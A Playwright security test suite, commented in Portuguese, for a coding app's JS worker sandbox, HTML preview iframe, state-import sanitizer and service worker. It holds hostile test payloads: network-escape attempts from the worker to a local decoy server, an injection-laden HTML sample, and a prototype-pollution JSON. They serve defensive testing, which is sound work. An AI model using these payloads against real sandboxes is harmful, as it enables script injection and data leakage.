/* Testes de segurança com navegador real: worker JS sem rede, preview HTML sem execução nem rede, importação maliciosa.
   Um servidor "isca" em outra origem conta qualquer requisição que escape; o esperado é zero. */
const path = require("path"); const http = require("http");
const pw = require(process.env.PLAYWRIGHT_MODULE || "playwright-core");
const BROWSER = process.env.BROWSER || "chromium"; let pass = 0, fail = 0;
const ok = (c, m) => { if (c) pass++; else { fail++; console.log("FALHA:", m); } };
(async () => {
  const { start } = await import(path.resolve(__dirname, "serve.mjs"));
  const port = 9100 + Math.floor(Math.random() * 40), leakPort = port + 50; const hits = [];
  const leak = http.createServer((req, res) => { hits.push(req.url); res.writeHead(200, { "Content-Type": "image/gif", "Access-Control-Allow-Origin": "*" }); res.end("x"); });
  await new Promise((r) => leak.listen(leakPort, "127.0.0.1", r));
  const srv = await start(process.env.DJ_ROOT ? path.resolve(process.env.DJ_ROOT) : path.resolve(__dirname, ".."), port);
  const opts = BROWSER === "chromium" ? { executablePath: process.env.CHROME_PATH || "/usr/bin/google-chrome", args: ["--no-sandbox"] } : {};
  const b = await pw[BROWSER].launch(opts); const ctx = await b.newContext(); const p = await ctx.newPage();
  const base = `http://127.0.0.1:${port}/index.html`; const L = `http://127.0.0.1:${leakPort}`;
  await p.goto(base); await p.waitForSelector("h1");

  // 1) Worker JS: tentativas de rede por vários caminhos
  const attempts = [
    `function f(){ try { fetch("${L}/w-fetch"); } catch(e){} return 1 }`,
    `function f(){ try { const x=new XMLHttpRequest(); x.open("GET","${L}/w-xhr"); x.send(); } catch(e){} return 1 }`,
    `function f(){ try { new WebSocket("ws://127.0.0.1:${leakPort}/w-ws"); } catch(e){} return 1 }`,
    `function f(){ try { navigator.sendBeacon("${L}/w-beacon","x"); } catch(e){} return 1 }`,
    `function f(){ try { importScripts("${L}/w-import.js"); } catch(e){} return 1 }`,
    `function f(){ try { Object.getPrototypeOf(self).fetch.call(self,"${L}/w-proto"); } catch(e){} return 1 }`,
    `function f(){ try { (0,eval)("fetch")("${L}/w-eval"); } catch(e){} return 1 }`,
    `function f(){ try { new Function("return this")().fetch("${L}/w-fn"); } catch(e){} return 1 }`,
    `function f(){ try { new Worker("${L}/w-worker.js"); } catch(e){} return 1 }`,
    `function f(){ try { new Worker(URL.createObjectURL(new Blob(['fetch("${L}/w-blobworker")']))); } catch(e){} return 1 }`,
  ];
  for (const code of attempts) {
    const r = await p.evaluate((code) => new Promise((res) => { const w = new Worker("./js/workers/js-worker.js"); const t = setTimeout(() => { w.terminate(); res("timeout"); }, 4000);
      w.onmessage = (e) => { clearTimeout(t); w.terminate(); res(e.data.type); }; w.postMessage({ code, fn: "f", cases: [[[], 1]] }); }), code);
    ok(r === "result" || r === "error", "worker respondeu (result/error): " + r);
  }
  await p.waitForTimeout(800);
  ok(hits.length === 0, "worker JS não vazou nenhuma requisição: " + JSON.stringify(hits));

  // 2) Preview HTML hostil
  const hostile = `<script>parent.postMessage("pwn-script","*")</script><img src="${L}/p-img" onerror="parent.postMessage('pwn-onerror','*')"><svg onload="parent.postMessage('pwn-svg','*')"><use href="${L}/p-use#x"/></svg>
<link rel="stylesheet" href="${L}/p-link.css"><meta http-equiv="refresh" content="0;url=${L}/p-meta"><style>@import "${L}/p-import.css";body{background:url(${L}/p-bg)}div{background:image-set("${L}/p-set" 1x)}@font-face{font-family:x;src:url(${L}/p-font)}</style>
<div style="background:url(${L}/p-inline)">x</div><a href="javascript:parent.postMessage('pwn-js','*')">l</a><form action="${L}/p-form"><input name=a><button>go</button></form><iframe src="${L}/p-iframe"></iframe><object data="${L}/p-obj"></object><embed src="${L}/p-embed"><video src="${L}/p-video"></video><base href="${L}/p-base/">`;
  const msgs = await p.evaluate(async (hostile) => {
    const got = []; addEventListener("message", (e) => { if (typeof e.data === "string") got.push(e.data); });
    const f = document.createElement("iframe"); f.setAttribute("sandbox", "allow-scripts"); f.src = "preview.html"; document.body.append(f);
    await new Promise((r) => { const on = (e) => { if (e.source === f.contentWindow && e.data && e.data.ready) { removeEventListener("message", on); r(); } }; addEventListener("message", on); });
    f.contentWindow.postMessage({ code: hostile }, "*"); await new Promise((r) => setTimeout(r, 1500)); return got; }, hostile);
  ok(msgs.length === 0, "preview não executou script do aluno: " + JSON.stringify(msgs));
  await p.waitForTimeout(500);
  ok(hits.length === 0, "preview não fez nenhuma requisição externa: " + JSON.stringify(hits));

  // 3) Importação maliciosa: protótipo, tipos errados, ids desconhecidos
  const res = await p.evaluate(async () => {
    const m = await import("./js/store.js"); const { TRACKS } = await import("./js/content/index.js");
    const ids = TRACKS.flatMap((t) => t.challenges.map((c) => c.id)); const catalog = { byId: new Map(TRACKS.flatMap((t) => t.challenges.map((c) => [c.id, c]))) };
    const bad = JSON.parse('{"__proto__":{"polluted":true},"completed":{"__proto__":{"xp":1},"constructor":{"xp":1},"' + ids[0] + '":{"xp":99999,"at":"x","attempts":-5,"hints":99}},"settings":{"theme":"<img src=x>","font":1e9},"drafts":{"' + ids[0] + '":"' + "a".repeat(50000) + '"},"attempts":"nope","achievements":{"__proto__":1,"inexistente":1}}');
    const r = m.sanitizeState(bad, catalog);
    return { polluted: ({}).polluted === true || Object.prototype.polluted === true, xp: r.state.completed[ids[0]] && r.state.completed[ids[0]].xp, hints: r.state.completed[ids[0]] && r.state.completed[ids[0]].hints, theme: r.state.settings.theme, font: r.state.settings.font, draft: (r.state.drafts[ids[0]] || "").length, attempts: Array.isArray(r.state.attempts), ach: Object.keys(r.state.achievements).length, base: catalog.byId.get(ids[0]).xp };
  });
  ok(!res.polluted, "sem poluição de protótipo"); ok(res.xp === res.base, "xp limitado ao do desafio: " + res.xp); ok(res.hints === 3, "hints limitado a 3: " + res.hints);
  ok(res.theme === "auto", "tema inválido descartado: " + res.theme); ok(res.font === 150, "fonte limitada: " + res.font); ok(res.draft === 12000, "rascunho limitado a 12000: " + res.draft);
  ok(res.attempts, "attempts continua array"); ok(res.ach === 0, "conquistas desconhecidas descartadas");

  // 4) Service worker só da mesma origem
  const sw = await p.evaluate(async () => { const r = await fetch("sw.js"); return r.text(); });
  ok(/u\.origin !== location\.origin\) return/.test(sw), "sw.js ignora requisições de outra origem");
  // Controle positivo: uma página sem CSP alcança o servidor isca (prova que o contador funciona)
  const c = await ctx.newPage(); await c.setContent(`<img src="${L}/controle">`); await c.waitForTimeout(600);
  ok(hits.includes("/controle"), "controle positivo: o servidor isca registra requisições (hits=" + JSON.stringify(hits) + ")");
  console.log(`${BROWSER}: ${pass} ok, ${fail} falhas, requisições vazadas (sem contar o controle): ${hits.filter((h) => h !== "/controle").length}`);
  await b.close(); srv.close(); leak.close(); process.exit(fail ? 1 : 0);
})();
